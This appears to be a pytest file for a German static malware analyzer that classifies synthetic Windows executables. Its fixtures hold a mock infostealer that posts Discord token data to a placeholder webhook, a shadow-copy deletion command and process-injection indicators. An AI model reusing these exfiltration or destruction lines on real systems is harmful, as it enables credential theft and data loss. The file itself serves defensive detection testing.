"""Programm zerlegen (assistant/programm_analyse.py): Kopf, Importe, Versions-Angaben, PyInstaller-Inhalt,
Faehigkeiten mit Belegen, Adressen und die Einschaetzung "was es sein koennte". Alle Dateien sind winzige,
selbst gebaute Programm-Gerueste (tests/_pe_bau.py) - nichts wird ausgefuehrt.

Verdaechtige Texte werden aus Bruchstuecken zusammengesetzt, damit diese Datei selbst kein Scan-Fund wird.
"""
from __future__ import annotations

from assistant import programm_analyse as P
from tests._pe_bau import mini_pe, pyinstaller_anhang


def _s(*teile: str) -> str:
    return "".join(teile)


WEBHOOK = _s("https://disc", "ord.com/api/web", "hooks/123456/abcDEF")
LEVELDB = _s("\\disc", "ord\\Local Storage\\level", "db")


def _analyse(tmp_path, daten: bytes, name: str = "x.exe") -> dict:
    p = tmp_path / name
    p.write_bytes(daten)
    return P.analysieren(p)


def test_kopf_importe_und_angaben(tmp_path):
    a = _analyse(tmp_path, mini_pe({"kernel32.dll": ["CreateProcessW", "ExitProcess"]}, oberflaeche=3,
                                   angaben={"CompanyName": "Beispiel GmbH", "OriginalFilename": "werkzeug.exe"}))
    assert a["pe"] and a["bits"] == "64-Bit" and a["oberflaeche"].startswith("Konsole")
    assert a["importe"]["kernel32.dll"] == ["CreateProcessW", "ExitProcess"]
    assert a["angaben"] == {"CompanyName": "Beispiel GmbH", "OriginalFilename": "werkzeug.exe"}
    assert a["gebaut"] == "14.11.2023" and not a["signatur_block"]
    assert [f["schluessel"] for f in a["faehigkeiten"]] == ["starten"]
    zeilen = P.kurzbefund(a)
    assert "„werkzeug.exe“" in zeilen[1] and "Beispiel GmbH" in zeilen[1]


def test_kein_programm_und_mz_ohne_kopf(tmp_path):
    assert _analyse(tmp_path, b"%PDF-1.7 ...", "a.pdf") == {"pfad": str(tmp_path / "a.pdf"), "name": "a.pdf",
                                                            "groesse": 12, "pe": False, "programm": False}
    a = _analyse(tmp_path, b"MZ" + b"\0" * 50, "b.pdf")
    assert a["programm"] and not a["pe"]
    assert P.bericht(_analyse(tmp_path, b"hallo", "c.txt"))["teile"][0]["titel"] == "Kein Programm"


def test_python_stealer_im_pyinstaller_paket(tmp_path):
    skript = _s("import requests, os\np = os.getenv('APPDATA') + r'", LEVELDB, "'\n",
                "requests.post('", WEBHOOK, "', data=open(p).read())\n").encode()
    anhang = pyinstaller_anhang([("pyiboot01_bootstrap", "s", b"boot", True), ("gratis_skins", "s", skript, True),
                                 ("python314.dll", "b", b"dll", False), ("PYZ-00.pyz", "z", b"pyz", False)])
    a = _analyse(tmp_path, mini_pe({"kernel32.dll": ["CreateProcessW"]}, anhang=anhang))
    assert "Python (PyInstaller)" in a["gebaut_mit"]
    py = a["pyinstaller"]
    assert py["python"] == "3.14" and py["skripte"] == ["gratis_skins"] and py["bibliotheken"] == ["python314.dll"]
    assert a["adressen"]["versand"][0][0] == "Discord-Webhook"
    arten = {e["art"]: e for e in a["einschaetzung"]}
    assert arten["Infostealer"]["stark"] and "Discord-Webhook" in arten["Infostealer"]["text"]
    assert any(t["titel"].startswith("Eingepackt") for t in P.bericht(a)["teile"])


def test_python_belege_nur_bei_python_programmen(tmp_path):
    # "exec", "decompress", "subprocess" stehen auch in Go/C-Programmen - dort kein "versteckter Python-Code".
    a = _analyse(tmp_path, mini_pe(texte=[b"syscall exec decompress subprocess Popen"]))
    assert not any(f["schluessel"] in ("python_versteckt", "starten") for f in a["faehigkeiten"])


def test_adressen_ohne_versionsnummern_und_schema_adressen():
    adr = P.adressen(["Version 1.179.0.0", "2.33.66.07", "1.23.82.72", "http://www.w3.org/2001/XMLSchema",
                      "http://ns.adobe.com/xap/1.0/", "connect 45.13.12.7:4444", _s("http://185.", "2.3.4/a")])
    assert adr["ips"] == ["45.13.12.7", "185.2.3.4"]
    assert adr["urls"] == [_s("http://185.", "2.3.4/a")]


def test_einschaetzungen(tmp_path):
    keylogger = mini_pe({"user32.dll": ["GetAsyncKeyState"]}, texte=[b"[ENTER] passwort [BACKSPACE]"])
    assert [e["art"] for e in _analyse(tmp_path, keylogger)["einschaetzung"]] == ["Keylogger"]
    erpresser = mini_pe(texte=[_s(b"vssadmin.exe ".decode(), "delete shadows /all /quiet").encode()])
    assert _analyse(tmp_path, erpresser, "e.exe")["einschaetzung"][0]["art"] == "Erpresser-Software"
    injector = mini_pe({"kernel32.dll": ["OpenProcess", "WriteProcessMemory", "CreateRemoteThread"]})
    e = _analyse(tmp_path, injector, "i.exe")["einschaetzung"]
    assert e[0]["art"] == "Injector" and not e[0]["stark"]
    installer = mini_pe(texte=[b"Nullsoft Install System v3.10"])
    assert _analyse(tmp_path, installer, "s.exe")["einschaetzung"][0]["art"] == "Installationsprogramm"
    harmlos = _analyse(tmp_path, mini_pe(), "h.exe")
    assert harmlos["einschaetzung"] == [] and "Keine typischen" in P.kurzbefund(harmlos)[-1]


def test_novas_eigener_starter_wird_erkannt(tmp_path):
    starter = mini_pe({"mscoree.dll": ["_CorExeMain"]},
                      texte=[b"DownloadString", b"ProcessStartInfo", b"WebClient",
                             b"https://github.com/GermanClaude/Selbst-lernende-KI/releases"],
                      angaben={"ProductName": "Nova - Selbst-lernende KI", "OriginalFilename": "KI-App.exe"})
    arten = [e["art"] for e in _analyse(tmp_path, starter, "KI-App.exe")["einschaetzung"]]
    assert arten == ["Nova"]                                  # kein "Downloader möglich"
    gefaelscht = mini_pe(texte=[b"DownloadString", b"ProcessStartInfo", b"https://boese.example/x"],
                         angaben={"ProductName": "Nova - Selbst-lernende KI"})
    assert "Downloader" in [e["art"] for e in _analyse(tmp_path, gefaelscht, "f.exe")["einschaetzung"]]


def test_entropie_und_gepackte_abschnitte(tmp_path):
    import os

    assert P.entropie(b"\0" * 100) == 0.0 and P.entropie(bytes(range(256)) * 4) == 8.0
    a = _analyse(tmp_path, mini_pe(abschnitt_namen=("UPX0", "UPX1", ".rsrc"), text_inhalt=os.urandom(40_000)))
    assert "UPX-gepackt" in a["gebaut_mit"] and a["gepackt"] == ["UPX0"]
